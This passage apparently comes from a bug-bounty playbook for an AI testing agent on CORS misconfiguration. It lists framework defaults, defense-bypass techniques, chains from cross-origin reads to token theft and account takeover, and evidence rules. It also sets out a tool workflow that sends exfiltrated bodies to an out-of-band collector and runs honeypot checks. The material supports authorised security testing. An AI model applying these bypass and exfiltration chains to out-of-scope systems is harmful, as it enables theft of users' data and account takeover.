| Django `django-cors-headers` with `CORS_ALLOW_ALL_ORIGINS=True` | Reflects all origins | With `CORS_ALLOW_CREDENTIALS=True` the browser read is open; dev config that ships to production |
| Rails `rack-cors` with `origins '*'` | Wildcard origin | Safe without credentials, broken when a route adds `credentials: true` |
| Nginx (`$http_origin` reflection) | Reflects the request variable | No validation by default; needs an `if` or `map` allowlist |
| Cloudflare transform rules or Workers | No CORS headers by default | Custom Workers reflect for convenience; the cache does not key on origin unless `Vary` is honored |
| AWS API Gateway | Per-resource configuration; the console suggests `*` | Default console setup is wildcard; a Lambda authorizer may add credentials independently |
| Spring `@CrossOrigin` with no params | `ACAO: *` | Older Spring reflects the origin when `allowCredentials=true` is set without `allowedOrigins` |
| WordPress `/wp-json/` | Reflects origin for broad cross-origin support | Recurring surface when combined with a CDN cache or a permissive plugin |

## Defense-bypass pairs

| Defense | Bypass technique | Conditions |
|---|---|---|
| Regex allowlist | Origin string manipulation: prefix, suffix, substring, encoding | The regex has no anchored host-component parse |
| `ACAO: *` blocks credentials by spec | Server reflects the origin dynamically instead of `*` | A dev "fixed" the browser rejection by reflecting |
| Preflight blocks custom content type | Switch to `text/plain` or form-encoded; the server still parses JSON | The server is content-type agnostic; the write executes even if the read is blocked |
| `SameSite=Lax` session cookie | A same-site attacker origin (subdomain, user content, takeover) sends the Lax cookie on a cross-origin subresource request; top-level navigations carry it too; older browsers default to `None` | The attacker can reach a host under the registrable domain, or the victim browser predates 2020 defaults |
| CSRF token validated server-side | CORS read leaks the token, then a token-bearing form POST | The token is readable cross-origin with credentials |
| CSP `script-src 'self'` | No defeat is needed for the read itself; the exfil page runs on your own origin. When the chain needs script on the target, a DOM XSS through a postMessage handler that writes to `innerHTML`, or a `javascript:` URI in `location.href`, is not blocked by `script-src` | The exfil page is yours; the sink belongs to `postmessage-security`, and CORS trust only decides whether the same origin is also API-trusted |
| HSTS blocks HTTP-scheme origins | HSTS covers only visited or preloaded hosts; a first visit can be intercepted before the header is seen | The scheme-validation row is live and the host is not preloaded |
| `Vary: Origin` prevents cache abuse | A CDN that ignores `Vary`, or a response that omits it | Hand to `cache-poisoning`; not a CORS read |

## Chain to impact

| Chain | Steps | What turns it into severity |
|---|---|---|
| Credentialed reflection to data theft | Reflected `ACAO` plus `ACAC: true`, cookie eligible; attacker page reads the victim's API body | Per-user fields in the body: PII, addresses, identifiers, balances |
| CORS read to CSRF token to account takeover | Read the token, then a token-bearing form POST changes email or password | The read supplies the only missing CSRF factor |
| Subdomain XSS plus wildcard CORS to data theft | Script on a subdomain under the allowed apex reads the API; the subdomain is same-site, so Lax cookies flow | Any XSS on any subdomain becomes API-wide data access |
| Subdomain takeover plus wildcard CORS | Claim a dangling subdomain, then read the API from a trusted origin | Persistent, low-noise data access with no XSS needed |
| Null-origin acceptance to data theft | Sandboxed iframe reads the API with the victim's cookies | Works without owning a domain, so delivery is cheap |
| Read to session or API token to takeover | The body or an exposed header carries a JWT, session id or API key | The token is replayable outside the browser; prove it with a replay |
| Preflight bypass to state modification | The actual request is accepted from the attacker origin without a matching preflight | A write endpoint with no CSRF token and no origin re-check |
| Cache boundary to denial | Missing `Vary: Origin` stores one origin's `ACAO` for all | Cross-origin consumers break; ownership is `cache-poisoning` |
| Internal-origin trust to internal application access | The internal app allowlists `http://localhost:3000` with credentials; a victim browser running script on a local origin reads internal data with the victim's network position | Internal data reachable from the browser, not just from the LAN |
| Login CSRF plus CORS | Victim is logged into the attacker's session, then the attacker reads the victim's actions in that session | Session activity surveillance rather than credential theft |
| Self-XSS on a trusted widget plus a relay | A widget origin holds the XSS; a postMessage relay carries it to the parent | `postmessage-security` owns the relay; CORS trust only decides whether the widget origin is also API-trusted |

## Validation

1. Show an `ACAO` equal to a browser-emittable attacker origin with `ACAC: true`, then a browser read
   of the authenticated body in a session where the victim cookie was sent.
2. Show the cookie precondition: the captured request carries the session cookie, and the
   `Set-Cookie` attributes (or same-site attacker origin) explain why.
3. Show a principal marker: a value unique to victim account A appears in the body read from the
   attacker page, and account B's value differs.
4. For a bypass, show the accepted variant is emittable by a browser, then prove it in the browser,
   not only in `curl`.
5. For a preflight or simple-request claim, show both the `OPTIONS` transcript and the actual
   request, and state whether the script could read the response.
6. For a state change, show the request that changed your account and the post-state verification,
   then revert it.
7. Record negatives with the same matrix: the origin, the headers, and why the probe failed.

## False positives

- `ACAO: *` without `ACAC: true`: uncredentialed public data only; exploitable only when the body
  holds another principal's data or a token that needs no cookie.
- Reflected origin with no `ACAC: true`: the browser blocks the credentialed read in the prefetch
  rules; an uncredentialed read of public JSON is not a finding.
- CORS configured on endpoints that return only public data.
- Reflected origin plus credentials but a `SameSite=Lax` cookie and only a third-party attacker
  origin: no credential is sent, so there is no authenticated read. This is a header finding with a
  capped severity until a same-site origin is available.
- `ACAO: *` plus `ACAC: true`: browsers refuse the pair; a non-browser client ignoring CORS is an
  SSRF or tooling angle, not a cross-origin read.
- The origin is echoed in a non-CORS header (a debug echo, `Content-Security-Policy`, a log id):
  not a permission.
- `Vary: Origin` present on the response: no cache boundary; the CORS question is unchanged.
- A strict exact-match allowlist with an anchored host parse: the bypass matrix rows are
  theoretical until one is accepted by the browser.
- `OPTIONS` answers permissively while the actual response has no `ACAO`: the write may land, but
  the read does not; classify it as CSRF-adjacent.
- `ACAO` value with a trailing slash, different case or path: the browser comparison fails.
- Duplicate `ACAO` headers: browsers fail the check.
- An internal-origin acceptance you cannot reach from a victim browser: real defect, no delivery
  path yet; record the precondition you would need.
- Your own account's data read with your own session is a proof of the primitive, not a victim
  impact claim; state which principal the data belonged to.

## Evidence bar

The recorder needs the header pair plus a browser read; a header matrix alone is a fact, not a
finding. In captures:

- The origin matrix: baseline with no `Origin`, a legitimate origin, the attacker origin and each
  bypass variant, with status, length, `ACAO`, `ACAC`, `Vary` and three repeats per row.
- The cookie transcript: `Set-Cookie` attributes from the login response, or the same-site argument
  that explains why the cookie was eligible.
- The browser capture: the attacker page URL, the target request with its `Cookie` header, the
  response body, the collector hit with the token, and a screenshot pointer.
- The principal marker: the field that differs between account A and account B, with the redacted
  value shape.
- The preflight transcript when a write or a custom header is claimed.
- The state-change verification for a chain claim, plus the revert.
- A cache-boundary note that names `cache-poisoning` as the owner when the only effect is caching.

Rejected as evidence: a reflected `ACAO` with no `ACAC`, a `*` plus credentials pair presented as a
read, a browser read of an anonymous body, a bypass variant no browser emits, a header echo in a
non-CORS header, an internal-origin defect with no delivery path presented as exploitable, and a
screenshot of a response you fetched with `curl` from your own jar.

## Platform execution path

1. `chain-building` with `vulnclass="cors-misconfiguration"` for the chain skeleton and the proof
   bar before spending a round.
2. `program_intel` with `action="scope"` and the platform and handle to confirm every host in the
   matrix is in scope; `action="detail"` when severity is contested.
3. `traffic_search` with `host`, `contains` and `body_contains` to find the CORS response already
   captured, then `traffic_get` with the row `id` for the raw pair. Reuse before re-sending.
4. `obsidra_test_account` with `action="plan"` then `action="register"` for two identities;
   `action="reveal"` for the login credential. Two accounts are what turn "my data" into "a
   principal marker".
5. `traffic_blob` when the account bootstrap or settings page must be read for a token shape before
   writing the harvest step.
6. `browser_session` `action="open"` for the profile lease, `action="navigate"` to the lab page and
   to the target, and `action="screenshot"` for the rendered proof. Keep the victim profile separate
   from the attacker fetch.
7. `oob_create` a collector channel for the exfiltrated body; `oob_hits` with the token and
   `after_id` until the hit arrives. A read without a collector hit is a claim.
8. `record_fact` per verdict, one summarising fact per route: `summary` is the conclusion, `detail`
   the matrix row with the exact origin strings, `evidence` the one-line observed response,
   `confidence` `observed` or `inferred`.
9. `report_finding` with `vulnclass`, a `name` naming the endpoint and the predicate defect,
   `severity`, `summary`, `evidence` (the matrix plus the browser transcript), `description` (root
   cause), `impact` (the data reached) and `remediation`.
10. `bind_finding_traffic` with the `finding_id` from `report_finding` and `traffic_refs` roles
    `baseline`, `proof` and `verification`; then `get_finding_traffic` and `update_finding_report`
    with the version actually read.
11. `honeypot_check` before a browser round on an unfamiliar host; `prove_goal` or `goal_met` only
    when the chain reaches another principal's data, not when a header reflects.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-048` | The three broken origin checks seen in the field: no check, `includes("target.com")` defeated by a host you register, and `origin === window.origin` where both sides read `null` in a sandboxed iframe. Test 3 and the substring row of Test 4 come from this record. |
| `given-014` | An origin-trust bug is about who receives, not who sends: a wildcard `targetOrigin` plus no opener check dumped the whole storage to any opener on load. The CORS analogue is that `ACAO` decides who may read, and the response fires without interaction. |
| `synack-070` | The same primitive at production scale: an unauthenticated retired page leaked the auth token to any opener, which is why a read primitive is filed with its chain, not as a header. |
| `vendor-024` | The browser does not enforce the same policy on every cross-origin channel: WebSocket handshakes need a server-side `Origin` check, and `SameSite` narrows but does not close the class. Test 9's socket handshake and the credential precondition both follow from it. |
| `synack-063` | Script on a subdomain plus cookie scope is the escalation path: a parent-domain cookie is readable by every subdomain, and the subdomain is same-site, which is exactly why the wildcard-allowlist rows are worth a browser proof. |
| `vendor-011` | `SameSite` does not isolate sibling subdomains; an attacker-influenced subdomain can set and read parent-domain cookies. The attacker-origin viability in Test 1 and the subdomain chains follow. |
| `synack-024` | A cache keys only some request parts, so a value it does not key reaches other clients. Test 8 exists because an origin-dependent header in a shared cache is a cache-key question owned by `cache-poisoning`. |
| `vendor-021` | The protected-looking rule is not the only door: the same backend is often reachable through a less restricted listener or route. Test every route and host for its own CORS headers instead of trusting the global config. |

## Pro tips

1. Always test with `credentials: 'include'` in the PoC; without it the impact is public data only.
2. Reflected origin plus `ACAC: true` is the canonical pair, but the finding still needs a browser
   read and a principal marker. Say which principal the data belonged to.
3. `null` acceptance is overlooked and cheap to deliver: a sandboxed iframe needs no domain.
4. Test every route and host separately. Middleware order, per-route overrides and separate API
   gateways produce different predicates on the same backend.
5. Subdomain CORS is only exploitable when you can reach a subdomain: takeover, XSS, or user
   content. Pair the finding with the reachable path or cap the severity.
6. A missing `Vary: Origin` is a cache finding: send from two different origins and compare `X-Cache`, `Age` and `CF-Cache-Status`, then hand it to `cache-poisoning` instead of inflating the CORS write-up.
7. WebSocket `Origin` checks are application-level and separate from CORS; test them separately.
8. Build the PoC page and run it; a header reflection in a transcript is not the same as a read.
9. WordPress `/wp-json/` is a recurring surface; probe it on any WordPress target and on plugin
   endpoints that add their own headers.
10. CORS does not prevent CSRF: it only blocks reading the response. A form-encoded POST executes
    even when the read is blocked; file the state change with the CSRF owner if that is the effect.
11. Escalate the read to a state change when the body carries a CSRF token or a session token. The
    severity gap between a data leak and account takeover is the difference between a low and a
    critical report.
12. Test an HTTP-scheme origin against an HTTPS API. If it is trusted, an on-network attacker can
    inject script into an HTTP page that reads the HTTPS API with the victim's cookies, provided the
    cookie is `SameSite=None` (the HTTP page is cross-site with the API under schemeful `SameSite`).
13. Read `Access-Control-Expose-Headers` too: a token header exposed to a permissive origin is a
    leak with no body involved.
14. When a header is refused by the browser, record the refusal: it separates a permissive-looking
    config from a working one and stops a false positive before triage sees it.

## Summary

CORS misconfiguration is a server-side predicate that names an origin the attacker can reach,
combined with credentials the browser will actually send. The procedure is: inventory routes and
capture, read the cookie precondition, sweep origins and variants against the same path, prove the
read in a browser with two accounts, then escalate to a token or a state change. The completion gate
is the probe matrix with evidence, the evidence bar is the browser read with a principal marker, and
the platform tools are how that evidence becomes a finding instead of a transcript.
